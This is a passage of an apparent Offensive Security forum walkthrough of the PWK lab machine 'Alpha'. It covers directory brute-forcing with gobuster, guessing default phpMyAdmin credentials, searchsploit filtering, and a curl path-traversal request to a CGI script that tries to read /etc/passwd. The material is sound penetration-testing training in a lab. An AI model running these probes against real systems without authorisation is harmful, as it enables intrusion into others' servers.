                   some time, so its a good idea to kick it off early.
                   Start looking up if theres any vulnerability in the services and applications so far.


              So our plan of action, start to check if there's any more web applications on the server (we are not worried about being stealthy
              in this attack), and then start researching any known issues and vulnerabilities in software.



              PWB/OSCP (2011) | WiFu/OSWP (2013) | CTP/OSCE (2013) | AWAE (2015) | AWE (2016)



                                                                                                              Reply       Reply With Quote



                05-17-2016,   07:59 AM                                                                                                         #8

                              g0tmi1k                                                                                      Join Date:    Jun 2011
                              Offsec Staff
                                                                                                                           Posts:            462




18 of 32                                                                                                                                      5/10/17, 9:56 AM

## Page 19

Offensive Security's Complete Guide to Alpha                                                  https://forums.offensive-security.com/showthread.php?t=4689



              Information Gathering
              Web Application (Hidden)
              Robots(.txt) vs Spiders
              A quick check to see if there's anything the system administrator wouldn't want a Internet spider to index:
              Note: For common/default values to look/check for: https://github.com/h5bp/html5-boilerplate

                 Code:
                  root@kali:~# curl 10.11.1.71/robots.txt -s | html2text
                  ****** Not Found ******
                  The requested URL /robots.txt was not found on this server.
                  ===========================================
                       Apache/2.4.7 (Ubuntu) Server at 10.11.1.71 Port 80
                  root@kali:~#




              Useful tool: parsero



              URL Brute Force (General)
              Brute forcing doesn't always mean passwords attacks. Its the process of guessing, by trying certain combinations (either
              pre-defined from a dictionary/wordlist or trying every possible value, increasing its value each time). We can apply this to URLs
              too.
              There's various tools to help us do this, such as: DirB (CLI), DirBuster (GUI), wfuzz (CLI), Burp Suite (GUI), and my
              favourite Gobuster (CLI).
              Just like password brute forcing, it doesn't matter how "good" a tool is, the key is the wordlist. If the "magic" value isn't in
              the wordlist, its not going to be discovered. And keep in mind the longer the wordlist, the longer the attack will take.
              Note: The labs have been designed so you should not be brute forcing anything for more than 30 minutes.

              Some of the mentioned tools come with their own wordlists with them (such as DirB & wfuzz) which have commonly found URLs
              - and you can mix and match the tools to the wordlists.
              However, there is a dedicated project called "SecList" which aims to cover as many general/generic wordlists as possible (for
              every topic). Its worth having a quick explore:

                    DirB - /usr/share/dirb/wordlists/
                    wfuzz - /usr/share/wfuzz/wordlist/
                    SecList - /usr/share/seclists/

              Note: Depending on your Kali version, you may have to install them (apt-get install -y [name])

                 Code:
                  root@kali:~# gobuster -u http://10.11.1.71/ \
                    -w /usr/share/seclists/Discovery/Web_Content/common.txt \
                    -s '200,204,301,302,307,403,500' -e

                  =====================================================
                  Gobuster v1.0 (DIR support by OJ Reeves @TheColonial)
                                 (DNS support by Peleus     @0x42424242)
                  =====================================================
                  [+] Mode          : dir
                  [+] Url/Domain    : http://10.11.1.71/
                  [+] Threads       : 10
                  [+] Wordlist      : /usr/share/seclists/Discovery/Web_Content/common.txt
                  [+] Status codes : 500,200,204,301,302,307,403
                  [+] Expanded      : true
                  =====================================================
                  http://10.11.1.71/.hta (Status: 403)
                  http://10.11.1.71/.htaccess (Status: 403)
                  http://10.11.1.71/.htpasswd (Status: 403)
                  http://10.11.1.71/cache (Status: 301)
                  http://10.11.1.71/cgi-bin/ (Status: 403)
                  http://10.11.1.71/core (Status: 301)
                  http://10.11.1.71/custom (Status: 301)
                  http://10.11.1.71/index.php (Status: 302)
                  http://10.11.1.71/javascript (Status: 301)
                  http://10.11.1.71/phpmyadmin (Status: 301)
                  http://10.11.1.71/server-status (Status: 403)
                  http://10.11.1.71/site (Status: 301)
                  http://10.11.1.71/templates (Status: 301)
                  ...SNIP...
                  root@kali:~#




19 of 32                                                                                                                                     5/10/17, 9:56 AM

## Page 20

Offensive Security's Complete Guide to Alpha                                                            https://forums.offensive-security.com/showthread.php?t=4689




              So let's break these values down:


                  /index.php (Status: 302)
                  /cache (Status: 301)
                  /core (Status: 301)
                  /custom (Status: 301)
                  /javascript (Status: 301)
                  /phpmyadmin (Status: 301) <-- Could be something.
                  /site (Status: 301)
                  /templates (Status: 301)
                  /.hta, /.htaccess, /.htpasswd (Status: 403) <-- Good chance "dot files" are not allowed to be accessed directly.
                  /cgi-bin/ (Status: 403) <-- Could be something.
                  /server-status (Status: 403) <-- Shame. Might of got some nice information about the machine.


              Options now:

                   Poke around at phpMyAdmin.
                   Try a different wordlist. Either/mixture/all:
                         Another general one.
                         One targeted towards: /cgi-bin/.
                         ...We don't have enough (custom) information to generate one towards our target (using
                         CeWL/wordhound), as its using a sample page.

                   Start researching vulnerabilities and issues in known software.
                          The later we do this, hopefully we will know more about the target and have more to research,
                          increasing the possible attack surface.


              phpMyAdmin
              So using iceweasel/firefox/chrome, we can navigate to http://10.11.1.71/phpmyadmin and see the following:




20 of 32                                                                                                                                         5/10/17, 9:56 AM

## Page 21

Offensive Security's Complete Guide to Alpha                                                 https://forums.offensive-security.com/showthread.php?t=4689




              We manually try a few default values such as:

                    admin \ "" (blank), admin \ admin, admin \ password
                    root \ "" (blank), root \ root, root \ password


              However, it wasn't successful. A Google search shows the default passwords depends on how phpMyAdmin was installed and the
              OS and it's version - we tried every value.
              We could start a online password attack on it, however the chance of it being successful is slim. We'll put a pin it in now, and
              put it at the end of to "try list" so we will revisit it at a later time (if required).


              URL Brute Force (CGI)
              So next on our list, another wordlist to try! As we have already done a wordlist of common values, let's use what we learnt from
              it and start to get a specific/specialize, by targeting CGI URLs.
              All we are going to-do, is re-run the same command as last time, however switch out the wordlist with another one from
              SecList:

                 Code:
                  root@kali:~# gobuster -u http://10.11.1.71/ \
                    -w /usr/share/seclists/Discovery/Web_Content/cgis.txt \
                    -s '200,204,301,302,307,403,500' -e

                  =====================================================
                  Gobuster v1.0 (DIR support by OJ Reeves @TheColonial)
                                 (DNS support by Peleus     @0x42424242)
                  =====================================================
                  [+] Mode          : dir
                  [+] Url/Domain    : http://10.11.1.71/
                  [+] Threads       : 10
                  [+] Wordlist      : /usr/share/seclists/Discovery/Web_Content/cgis.txt
                  [+] Status codes : 204,301,302,307,403,500,200
                  [+] Expanded      : true
                  =====================================================
                  http://10.11.1.71/./ (Status: 302)
                  http://10.11.1.71/index.php?chemin=..%2F..%2F..%2F..%2F..%2F..%2F..%2F%2Fetc (Status: 302)
                  http://10.11.1.71/index.php/123 (Status: 302)
                  http://10.11.1.71/?mod=node&nid=some_thing&op=view (Status: 302)
                  http://10.11.1.71/?mod=some_thing&op=browse (Status: 302)
                  http://10.11.1.71/index.php?file=index.php (Status: 302)
                  ^C
                  root@kali:~#




21 of 32                                                                                                                                   5/10/17, 9:56 AM

## Page 22

Offensive Security's Complete Guide to Alpha                                                 https://forums.offensive-security.com/showthread.php?t=4689




              ...We killed it before it could complete. This is because we are just been flooded with data that we are not interested in right
              now (all those redirects - HTTP 302). Let's filter them out for the time being, if we need to, re-scan again with them enabled (we
              put it on our on "to try later" list).
              Useful: List of HTTP status codes

                 Code:
                  root@kali:~# gobuster -u http://10.11.1.71/ \
                    -w /usr/share/seclists/Discovery/Web_Content/cgis.txt \
                    -s '200,204,403,500' -e
                  ...SNIP...
                  [+] Status codes : 500,200,204,403
                  ...SNIP...
                  http://10.11.1.71/cgi-bin/admin.cgi?list=../../../../../../../../../../etc/passwd (Status: 200)
                  http://10.11.1.71/cgi-bin/ (Status: 403)
                  http://10.11.1.71/server-status (Status: 403)
                  http://10.11.1.71/phpmyadmin/ (Status: 200)
                  http://10.11.1.71/cgi-bin/admin.cgi (Status: 200)
                  http://10.11.1.71/cgi-bin/test.cgi (Status: 200)
                  http://10.11.1.71/cgi-bin/.htaccess (Status: 403)
                  http://10.11.1.71/cgi-bin/.htaccess.old (Status: 403)
                  http://10.11.1.71/cgi-bin/.htaccess.save (Status: 403)
                  http://10.11.1.71/cgi-bin/.htpasswd (Status: 403)
                  http://10.11.1.71/cgi-bin/.htaccess~ (Status: 403)
                  http://10.11.1.71/.htpasswd (Status: 403)
                  http://10.11.1.71/.htaccess (Status: 403)
                  http://10.11.1.71/icons/ (Status: 403)
                  ...SNIP...
                  root@kali:~#




22 of 32                                                                                                                                    5/10/17, 9:56 AM

## Page 23

Offensive Security's Complete Guide to Alpha                                                                    https://forums.offensive-security.com/showthread.php?t=4689




              Let's break it down again:


                   /cgi-bin/ (Status: 403) <-- We can't access in the index page... but...
                   /cgi-bin/admin.cgi (Status: 200) <-- ...we can any page (if we know/guess the address!). Could be something.
                   /cgi-bin/admin.cgi?list=../../../../../../../../../../etc/passwd (Status: 200) <-- This might be a LFI vulnerability (if it accepts/uses 'list' as a
                   input).
                   /cgi-bin/test.cgi (Status: 200) <-- Could be something.
                   /phpmyadmin/ (Status: 200) <-- Knew this already for last time.
                   /cgi-bin/.htaccess, /cgi-bin/.htaccess.old, /cgi-bin/.htaccess.save, /cgi-bin/.htpasswd, /cgi-bin/.htaccess~, /.htpasswd, /.htaccess
                   (Status: 403) <-- Like last time, good chance "dot files" are not allowed to be accessed.
                   /server-status (Status: 403) <-- Like last time, Can't use it to get some nice information about the machine.
                   /icons/ (Status: 403) <-- Not helpful.


              The take away on it this time around, anything starting with ".hta" is blocked.
              This has NOT been applied to "./cgi-bin/" URLs, so if you can guess/predict what's on the target, we can access them (just not
              the index page!).

              Summary
              We have three hidden URLs to look at:

                    http://10.11.1.71/phpmyadmin/
                    http://10.11.1.71/cgi-bin/admin.cgi
                    http://10.11.1.71/cgi-bin/test.cgi
              Last edited by g0tmi1k; 07-22-2016 at 03:34 PM.




                                                                                                                                   Reply          Reply With Quote



                05-18-2016,     11:19 AM                                                                                                                                   #9

                               g0tmi1k                                                                                                             Join Date:      Jun 2011
                               Offsec Staff
                                                                                                                                                   Posts:                 462




23 of 32                                                                                                                                                                  5/10/17, 9:56 AM

## Page 24

Offensive Security's Complete Guide to Alpha                                                  https://forums.offensive-security.com/showthread.php?t=4689



              Information Gathering
              Vulnerabilities vs Exploits vs CVEs
              A quick overview of a few terms:

                    A vulnerability is flaw in a system which COULD provide an attacker with a way into the software itself, in a
                    unattended manner.
                          It is not an open door, but a weak door, which MIGHT allow an attacker a way in.

                    A exploit is the way INTO the system. An attacker turns the vulnerability into a method into the system.
                         An exploit is the tool used to bust down the door - allowing the attacker to walk through the door.

                    0day means the exploit has been known about for less than a day. So the software authors didn't have any
                    notice/chance to create a patch, to protect from the vulnerability.
                          Someone has found a way to bust down a door without giving the chance to put up any protections,
                          stopping the attack from happening.

                    1day means the vulnerability is publicly known about, allowing for the software authors to create a patch. However,
                    there isn't yet any public exploit code.
                          Able to protect a door from being busted down even though there isn't yet a known way to open the
                          door.

                    CVE is a standard, for making a list of vulnerabilities, using a certain naming format and terms. It makes it easier to
                    identity and reference vulnerabilities.
                           Able to identity what the issue is.

                    A "feature" is using the software how it was designed in order to perform an action
                          Such as allowing file uploads on a web site, to share pictures, might also allow for web shells to be
                          uploaded.


              Please note:
                    Not every vulnerability can be exploited (for various reasons).
                    Not every vulnerability has an exploit (for various reasons).
                    Not every vulnerability or exploit is "public" (Sometimes are kept "private" so they are not shared with anyone or
                    required to be purchased. Sometimes these vulnerabilities are not even publicly known about!)
                    Not every vulnerability has a CVE (for various reasons).
                    There are other naming conventions than CVEs to identity issues (such as Microsoft's Bulletins).
                    There might be multiple exploits for the same vulnerability (e.g. re-written in different coding languages).
                    One exploit might use/target multiple vulnerabilities.
                    Exploits may get updated over time (just like any other software)!
                    Exploits may affect a range of software versions (depends on the vulnerability, which depends on the code used in
                    the software in the first place).
                    It's possible to chain vulnerabilities to create a exploit (Allowing to access/reach places in code which normally
                    wouldn't be accessible).
                    Some "Denial of Service (DoS)" exploits are the beginning of creating a PoC exploit. Not every DoS exploit can be
                    converted (goes back to not every vulnerability can be exploited).
                    A "Proof of Concept (PoC)" exploit is to demonstrate the vulnerability is exploitable. Depending on the state of the
                    PoC, it may require work in order to reach desired goal (E.g. it displays a pop up alert, rather than executing
                    commands on the target). These are not always stable.
                    A weaponized exploit, means the payload will work for everyone/anyone every time, out of the box without any
                    configuration needed. These are stable.
                    ...This is only a quick overview/guide!




              Attack Surface based on Target's Information
              Up till now, we really haven't tried to "hack" into the target - more about just being an end user and gathering information
              about the system (might of just tried a default. Using what we know, we have some information about the software installed on
              the target. Let's put what we know in order (based on the attack surface chance of being vulnerable):

                 1. Web Application - BigTree CMS 4.0.6
                 2. Web Technologies - PHP 5.5.9
                 3. Web Server - Apache 2.4.7
                 4. SSH Service - OpenSSH 6.6
                 5. Database - MySQL (Not sure on the version)
                 6. OS - Ubuntu (14.04? - not sure on the version)


              The justification for this, mainly comes from experience (background knowledge based on issues seen in the past):

                    We don't have direct access to either the OS or MySQL database, as well as know their version number at this
                    stage - which is why they are at the bottom.
                    SSH is known being 'stable' service - (which we know from researching CVEs).
                    The web server is relatively modern. Theres only a very slim chance there will be an vulnerable issue with it.
                    The PHP core itself (not user created code) has had various issues in recent years - so there is a chance it could be



24 of 32                                                                                                                                      5/10/17, 9:56 AM

## Page 25

Offensive Security's Complete Guide to Alpha                                                   https://forums.offensive-security.com/showthread.php?t=4689


                    vulnerable to *something*
                          however often requires a certain setting/actions, which lowers its possibility we can exploit something.

                    The highest chance of there being a exploit, allowing us to get a foot hold into the system, would be in the web
                    application.
                          This is because it is the newest technology so would have had less time to mature due to less
                          developers/pairs of eyes looking and working on the code.
                          It also has the largest attack surface based on it being able to access the database (nothing else which
                          we can interact with can).




              Exploit-Database & CVEs
              Exploit-Database (sometimes called, Exploit-DB or E-DB) is exactly what it says, a collection of exploits (all of which are free to
              access).
              This can be accessed either online via the web site (https://www.exploit-db.com/) or offline using the command line tool,
              searchsploit.
              Using them, it is possible to search for known exploits (not vulnerabilities!) using various terms/criteria, such as software,
              versions and CVEs.
              For more information about Exploit-DB, see here, else see here for SearchSploit.
              Note: Whilst there are other sources for exploits (such as SecurityFocus and PacketStorm), all the exploits you will require for
              the labs can be found on Exploit-DB (which is maintained by Offensive Security)!

              Useful tools: vFeed (allows searching for known vulnerabilities, not exploits), searchsploit (exploit database)

              Something to keep in mind, as the exploits hosted on Exploit-DB are submitted from the exploit authors, their exploit title
              formats may differ slightly. This means it may take multiple different search terms to find the exploit you are looking for (more
              about this later).
              This is when searching for CVEs is more useful, however it requires researching and knowing of a CVE value before hand...

              Useful CVE sites:
                    CVE lookup - https://www.cvedetails.com/vendor.php (Great to see an overview)
                    CVE information - https://www.cvedetails.com/cve/[CVE]
                    CVE information - http://cve.mitre.org/cgi-bin/cvename.cgi?name=[CVE]
                    CVE information - https://web.nvd.nist.gov/view/vuln/detail?vulnId=[CVE]
                    Depending on the site of the software, it may also be tracking CVEs on its own page (and often has a lot more
                    information about the issue) - e.g. https://security-tracker.debian.org/tracker/[CVE]
                    CVE sources - https://cve.mitre.org/data/refs/index.html


              Last edited by g0tmi1k; 11-22-2016 at 03:29 PM.




                                                                                                               Reply       Reply With Quote



                05-18-2016,   01:35 PM                                                                                                         #10

                              g0tmi1k                                                                                       Join Date:    Jun 2011
                              Offsec Staff
                                                                                                                            Posts:            462




              Information Gathering
              SearchSploit (Part 1)
              For the purpose of demonstrating searching, let's forget the attack surface ordering which was defined/discuss earlier. This will
              allow us to show additional tips on searching, allowing us to find exploits quicker.

              OpenSSH 6.6
              Let's see what we can find out about this service.

                 Code:
                  root@kali:~# searchsploit OpenSSH 6.6
                  ...




25 of 32                                                                                                                                       5/10/17, 9:56 AM

## Page 26

Offensive Security's Complete Guide to Alpha                                                  https://forums.offensive-security.com/showthread.php?t=4689




              Great start - 0 results.



              We were a little specific with what we searched for, so let's loosen it up, by removing the subversion.

                    Example #1: What if the exploit title was called "OpenSSH 6.x" (meaning for every subversion of v6?)?
                    Example #2: What if the title is "OpenSSH <= 6.8" (meaning every version of 6.8 and under)

              Side Note: This is something to always keep in mind when searching for Linux Kernel exploits!

                 Code:
                  root@kali:~# searchsploit OpenSSH 6
                  ...




              SearchSploit started searching in the path for "6", however, its not too many results to quickly eye ball.
              We soon see there isn't any exploits that would "fit". We are using two lose terms, and there isn't any other way they could be
              called so we can rule out this one for the time being (we add to our "to try" list about looking up CVEs and then search for
              them).



              Onto the next, Apache 2.4.7.

                 Code:
                  root@kali:~# searchsploit Apache 2.4.7
                  ...




              This might be an exact match for the software and version, however its not "helpful" for us for a few reasons.
                 1. Its a DoS exploit (based on the path - ./linux/dos/34133.txt) - not really going to help anyone here (its not labeled
                    as a PoC, and not looking to develop a PoC)
                 2. We know from brute forcing the URL that the page responded with a HTTP 403 request. As the title of the exploit
                    doesn't even hint at bypassing this limitation, its not going to work)

              Note: Developing a exploit from a DoS exploit is out of scope for OSCP, as it is NOT in the course material or syllabus.



              By using a bit of "grep fu", we are able to remove any DoS exploits in our searches. Example:

                 Code:
                  root@kali:~# searchsploit Apache 2.4.7 | grep -v '/dos/'
                  ...




26 of 32                                                                                                                                    5/10/17, 9:56 AM

## Page 27

Offensive Security's Complete Guide to Alpha                                                  https://forums.offensive-security.com/showthread.php?t=4689



              Note: We didn't use "grep -v 'dos'", as we want the slashes, hinting its a path. Else we might be filtering out "dos" from the
              titles (as grep isn't removing based on whole words!)



              Time to relax the search terms again, by trying: "searchsploit Apache 2.4" and searchsploit Apache 2.x"

                 Code:
                  root@kali:~# searchsploit apache 2.4 | grep -v '/dos/'
                  ...
                  root@kali:~# searchsploit apache 2.x | grep -v '/dos/'
                  ...




              None of these results are a good match for us.



              Time for the next software, PHP 5.5.9.
              This is were the power of bash's command line tools really help out (over using the web interface).

              We are wanting to search for PHP's "core", rather than PHP platform based exploits, or filenames with ".PHP" in it (its common
              in exploits titles to indicate the vulnerable web page).If we were to search like we have been, we would get 87 possible exploits
              (which will take a short while to look through - however we can do better!).

                 Code:
                  root@kali:~# searchsploit php 5.x
                  ...




              So what we are going to-do, is look at ONLY the exploit titles (by using "-t"), so we forget about the the exploit path (aka the
              platform):

                 Code:
                  root@kali:~# searchsploit -t php 5.x
                  ...




27 of 32                                                                                                                                       5/10/17, 9:56 AM

## Page 28

Offensive Security's Complete Guide to Alpha                                                  https://forums.offensive-security.com/showthread.php?t=4689




              That's a few unwanted results gone, but we can do better. Now, let's remove all DoS exploits (just like before).

                 Code:
                  root@kali:~# searchsploit -t php 5.x | grep -v '/dos/'
                  ...




              Now, let's try and remove all ".php" results (we are only after PHP's core, rather than web page ending with .php)..

                 Code:
                  root@kali:~# searchsploit -t php 5.x | grep -v '/dos/' | grep -vi '\.php' | head
                  ...




              Wait. That didn't work right. Why didn't that remove what we wanted?



              The problem is because of the highlighting. See how we search for 'php', and all the values in red? Now we are wanting to
              remove "dot php". But to us/end users that looks the same, but thats not how it is on Kali. This is because theres some
              "invisible" strings used, to perform the highlighting.
              Picking on "PHP-Nuke 1.0/2.5/3.0/4.x/5.x/6.x/7.x - user.php uname Parameter XSS Vulnerability"

                 Code:
                  user.\[\033[1;31m\]php




              So we can tell searchsploit not to add colour ("--colour"), thus making grep work as we want it to!

                 Code:
                  root@kali:~# searchsploit --colour -t php 5.x | grep -v '/dos/' | grep -vi '\.php'
                  ...




28 of 32                                                                                                                                  5/10/17, 9:56 AM

## Page 29

Offensive Security's Complete Guide to Alpha                                                   https://forums.offensive-security.com/showthread.php?t=4689




              Bingo! Much less!



              However, there is a slight mistake in the command. If a exploit has a ".PHP" file extension for the PHP core, it would be
              removed. We can fix this by adding a trailing space.
              Not completely perfect, as we are going to see...

                 Code:
                  root@kali:~# searchsploit --colour -t php 5.x | grep -v '/dos/' | grep -vi '\.php '
                  ...




              So we are removing potential exploits! However, we have added a few more false positive values back in.
              If we really want to get fancy, we can start to use "regex" (Regular Expressions) to filter all ".php" results expect for when the
              end of the line, ends with ".php"

                 Code:
                  root@kali:~# searchsploit --colour -t php 5.x | grep -v '/dos/' | grep -iv '\.php[^$]'
                  ...




29 of 32                                                                                                                                       5/10/17, 9:56 AM

## Page 30

Offensive Security's Complete Guide to Alpha                                                   https://forums.offensive-security.com/showthread.php?t=4689




              ...if we really want to get flashy, we can compress the line slightly by removing a pipe.

                 Code:
                  root@kali:~# searchsploit --colour -t php 5.x | grep -vi '/dos/\|\.php[^$]'
                  ...




              But we are not yet out of the woods!
              Let's also in a single command look for a "5.x" and "5.5" exploits. Can use either "grep '5\.\(5\|x\)'" or "grep '5\.5\|5\.x'"

                 Code:
                  root@kali:~# searchsploit --colour -t php 5 | grep -vi '/dos/\|\.php[^$]' | grep -i '5\.\(5\|x\)'
                  ...




              ...If you are saying to yourself now "but they both have 24 results" - correct! However, the latter command doesn't have the
              "header" and "footer" lines. So there is more exploits!



              So after all of that with SearchSploit, is there anything? Yes!
              After removing the "Windows" exploits (target is Ubuntu, remember?), as well as programs that use PHP in the name (such as
              "PHP-Nuke", "RapidKill Pro", "Gift Registry" etc), we get...

                 Code:
                  root@kali:~# searchsploit --colour -t php 5 | grep -vi '/dos/\|\.php[^$]' | grep -i '5\.\(5\|x\)' | \
                      grep -vi '/windows/\|PHP-Nuke\|RapidKill Pro\|Gift Registry\|Artiphp CMS'
                  ...




30 of 32                                                                                                                                     5/10/17, 9:56 AM

## Page 31

Offensive Security's Complete Guide to Alpha                                                           https://forums.offensive-security.com/showthread.php?t=4689




              Now we can manually remove the lower versions (e.g. 5.4.x), we have the following candidates:


                   PHP 4.x/5.x MySQL Safe_Mode Filesystem Circumvention Vulnerability (1), (2) & (3)
                   PHP 4.x/5.x - Html_Entity_Decode() Information Disclosure Vulnerability
                   PHP 5.x (< 5.6.2) - Bypass disable_functions (Shellshock Exploit)
                   PHP <= 7.0.4/5.5.33 - SNMP Format String Exploit


              We will make a note of theses and keep searching on.



              Our last one is BigTree 4.0.6.
              We have a feeling there's not going to be many results for this, so we are not going to include a version number directly in the
              search. Sometimes the web application is written as "BigTree CMS", "BigTreeCMS", "BigTree-CMS" or "BigTree_CMS". So
              let's also remove the CMS part.

                 Code:
                  root@kali:~# searchsploit bigtree
                  ...




              There isn't anything which would be a "perfect" match.
              There is a slim chance the 4.2.3 exploit might work, however theres been various subversion releases since then. Plus it
              requires authentication (which at this stage we do not have - nor even know of the login URL).



              Summary
              The highest change of success right now would be the PHP exploits:

                    PHP 4.x/5.x MySQL Safe_Mode Filesystem Circumvention Vulnerability (1), (2) & (3)
                    PHP 4.x/5.x - Html_Entity_Decode() Information Disclosure Vulnerability
                    PHP 5.x (< 5.6.2) - Bypass disable_functions (Shellshock Exploit)
                    PHP <= 7.0.4/5.5.33 - SNMP Format String Exploit
              Last edited by g0tmi1k; 02-15-2017 at 09:48 AM.




              PWB/OSCP (2011) | WiFu/OSWP (2013) | CTP/OSCE (2013) | AWAE (2015) | AWE (2016)



                                                                                                                     Reply       Reply With Quote



               Reply to Thread                                                                                         Page 1 of 10 1 2 3 ...         Last

                                                                                                                      Quick Navigation   10.11.1.71     Top


                                                                    « Previous Thread | Next Thread »




31 of 32                                                                                                                                               5/10/17, 9:56 AM

## Page 32

Offensive Security's Complete Guide to Alpha                                        https://forums.offensive-security.com/showthread.php?t=4689




              Posting Permissions

              You may post new threads                         BB code is On
              You may post replies                             Smilies are On
              You may post attachments                         [IMG] code is On
              You may edit your posts                          [VIDEO] code is On
                                                               HTML code is Off

                                                               Forum Rules




              -- Perfexion-Red                                                      | Contact Us | Offensive Security Training | Archive |


            All times are GMT. The time now is 04:56 PM.
            Powered by vBulletin® Version 4.2.4
            Copyright © 2017 vBulletin Solutions, Inc. All rights reserved.
            Offensive Security
            Skin designed by: SevenSkins




32 of 32                                                                                                                            5/10/17, 9:56 AM

## Page 33

Offensive Security's Complete Guide to Alpha - Page 2                                       https://forums.offensive-security.com/showthread.php?t=4689&page=2



                                                                                               Welcome, OS-28296   Notifications       My Profile   Settings   Log Out




              What's New?          Forum

            New Posts Private Messages FAQ Calendar Community         Forum Actions     Quick Links


               Forum     Pentesting With Kali     Lab Machines   Public Network     10.11.1.71     Offensive Security's Complete Guide to Alpha

                                                                                  Results 11 to 20 of 94   Page 2 of 10       First        1 2 3 4 ...         Last
               Reply to Thread

            Thread: Offensive Security's Complete Guide to Alpha

                                                                                                                                   Thread Tools     Search Thread


                05-19-2016,   10:48 AM                                                                                                                          #11

                              g0tmi1k                                                                                                      Join Date:      Jun 2011
                              Offsec Staff
                                                                                                                                           Posts:               462




              Information Gathering
              Web Application (CGI)
              So by now our URL brute force has completed, and we have started looking up exploits for the software we know of.
              Even though we have some good options of exploits to try, let's keep going and get some more information about the target
              (since we found a few other possible leads when brute forcing). The URLs in question:
                    http://10.11.1.71/cgi-bin/admin.cgi
                    http://10.11.1.71/cgi-bin/test.cgi




              /cgi-bin/admin.cgi
              Let's see what we are dealing with:

                 Code:
                  root@kali:~# curl -i http://10.11.1.71/cgi-bin/admin.cgi
                  HTTP/1.1 200 OK
                  Date: Thu, 19 May 2016 01:30:23 GMT
                  Server: Apache/2.4.7 (Ubuntu)
                  Vary: Accept-Encoding
                  Transfer-Encoding: chunked
                  Content-Type: text/html


                  < left>< pre>Perl verion is 5.18.2< br>HTTP Server is Apache 2.4.7. Modules: < br>Operating System is Ubuntu Linux 14.04 (kernel
                  Disk Usage: 1/4GB (38%)
                  CPU Load: 0.00


                  Current users:

                  Filesystem      Size          Used Avail Use% Mounted on
                  /dev/sda1       4.8G          1.8G 2.9G 38% /
                  none            4.0K             0 4.0K    0% /sys/fs/cgroup
                  udev            359M          4.0K 359M    1% /dev
                  tmpfs            74M          484K   74M   1% /run
                  none            5.0M             0 5.0M    0% /run/lock
                  none            370M             0 370M    0% /run/shm
                  none            100M             0 100M    0% /run/user
                  < /pre>root@kali:~#
                  root@kali:~#




1 of 32                                                                                                                                                         5/10/17, 9:55 AM

## Page 34

Offensive Security's Complete Guide to Alpha - Page 2                              https://forums.offensive-security.com/showthread.php?t=4689&page=2




              Notice how the HTTP header is different to the first request we made to the landing page? There is no longer the PHP field!



              For what it's worth, let's look at it being rendered:

                 Code:
                  root@kali:~# curl -i http://10.11.1.71/cgi-bin/admin.cgi -s | html2text
                  HTTP/1.1 200 OK Date: Thu, 19 May 2016 01:23:27 GMT Server: Apache/2.4.7
                  (Ubuntu) Vary: Accept-Encoding Transfer-Encoding: chunked Content-Type: text/
                  html
                  Perl verion is 5.18.2
                  HTTP Server is Apache 2.4.7. Modules:
                  Operating System is Ubuntu Linux 14.04 (kernel: 3.13.0-32-generic)
                  CPU: Intel(R) Xeon(R) CPU X5690 @ 3.47GHz
                  Statistics for CpuStats (all)
                    user      0.00
                    nice      0.00
                    system    0.00
                    idle      100.00
                    ioWait    0.00
                    total     0.00


                  Memory Usage: 596/738MB (80.76%)
                  Disk Usage: 1/4GB (38%)
                  CPU Load: 0.00


                  Current users:


                  Filesystem        Size   Used Avail Use% Mounted on
                  /dev/sda1         4.8G   1.8G 2.9G 38% /
                  none              4.0K      0 4.0K    0% /sys/fs/cgroup
                  udev              359M   4.0K 359M    1% /dev
                  tmpfs              74M   484K   74M   1% /run
                  none              5.0M      0 5.0M    0% /run/lock
                  none              370M      0 370M    0% /run/shm




2 of 32                                                                                                                                     5/10/17, 9:55 AM

## Page 35

Offensive Security's Complete Guide to Alpha - Page 2                                 https://forums.offensive-security.com/showthread.php?t=4689&page=2




              Lots of yummy information! We might be able to use this later when we get a local shell on the system...



              /cgi-bin/test.cgi
              And let's look now at the final URL:
              This time, we will write the HTML contents to a file so we can look at it offline.

                 Code:
                  root@kali:~# curl -i http://10.11.1.71/cgi-bin/test.cgi -s > test.cgi.txt
                  root@kali:~#
                  root@kali:~# wc -l test.cgi.txt
                  14278 test.cgi.txt
                  root@kali:~#
                  root@kali:~# head -n 15 test.cgi.txt
                  HTTP/1.1 200 OK
                  Date: Thu, 19 May 2016 01:42:35 GMT
                  Server: Apache/2.4.7 (Ubuntu)
                  Vary: Accept-Encoding
                  Transfer-Encoding: chunked
                  Content-Type: text/html

                  < pre>Hello,< br>This is a test:< br>4          /var/local
                  56    /var/log/upstart
                  12    /var/log/apt
                  8    /var/log/dbconfig-common
                  12    /var/log/installer/cdebconf
                  44    /var/log/installer
                  8    /var/log/landscape
                  4    /var/log/apache2
                  root@kali:~#
                  root@kali:~# tail test.cgi.txt
                  0    /dev/pts
                  0    /dev/bsg
                  0    /dev/mapper
                  0    /dev/input/by-path
                  0    /dev/input
                  0    /dev/net
                  0    /dev/cpu
                  4    /dev
                  1701548    /




3 of 32                                                                                                                                5/10/17, 9:55 AM

## Page 36

Offensive Security's Complete Guide to Alpha - Page 2                                 https://forums.offensive-security.com/showthread.php?t=4689&page=2




              It appears it is listing out the contents of the file system!



              Wordlist's Local File Inclusion (LFI)
              So when we were brute forcing the URLs, the wordlist contained a value for a Local File Inclusion (LFI) (hinted by "../" in the
              request). So let's check it out.
              Note, neither gobuster or seclist is a vulnerability scanner. The value was hardcoded into the wordlist - it didn't discover it. The
              results are only as good as your wordlist.

                 Code:
                  root@kali:~# curl 'http://10.11.1.71/cgi-bin/admin.cgi' -i -s > before
                  root@kali:~#
                  root@kali:~# curl 'http://10.11.1.71/cgi-bin/admin.cgi?list=../../../../../../../../../../etc/passwd' -i -s > after
                  root@kali:~#
                  root@kali:~# diff before after
                  2c2
                  < Date: Thu, 19 May 2016 01:54:26 GMT
                  ---
                  > Date: Thu, 19 May 2016 01:54:34 GMT
                  root@kali:~#




              So we can see there isn't any major differences on the page (just the requested time stamp in the header) - meaning the
              content is the same. There isn't a LFI vulnerability here.
              Note: You may notice there being a difference when you try it - based on the system load of the Alpha machine if other students
              are working on the box.

              If we wanted to test to see if these machines are dynamic or static outputs, we could start to create some noise/traffic to




4 of 32                                                                                                                                         5/10/17, 9:55 AM

## Page 37

Offensive Security's Complete Guide to Alpha - Page 2                                https://forums.offensive-security.com/showthread.php?t=4689&page=2


              increase log sizes and system load and monitor if it behaves differently...



              Summary
              We have discovered a module loaded by Apache, mod_cgi (which is what handles all the CGI requests), as well as what appears
              to be the first sign of "custom content", that isn't a stock template.
              Last edited by g0tmi1k; 07-22-2016 at 03:42 PM.




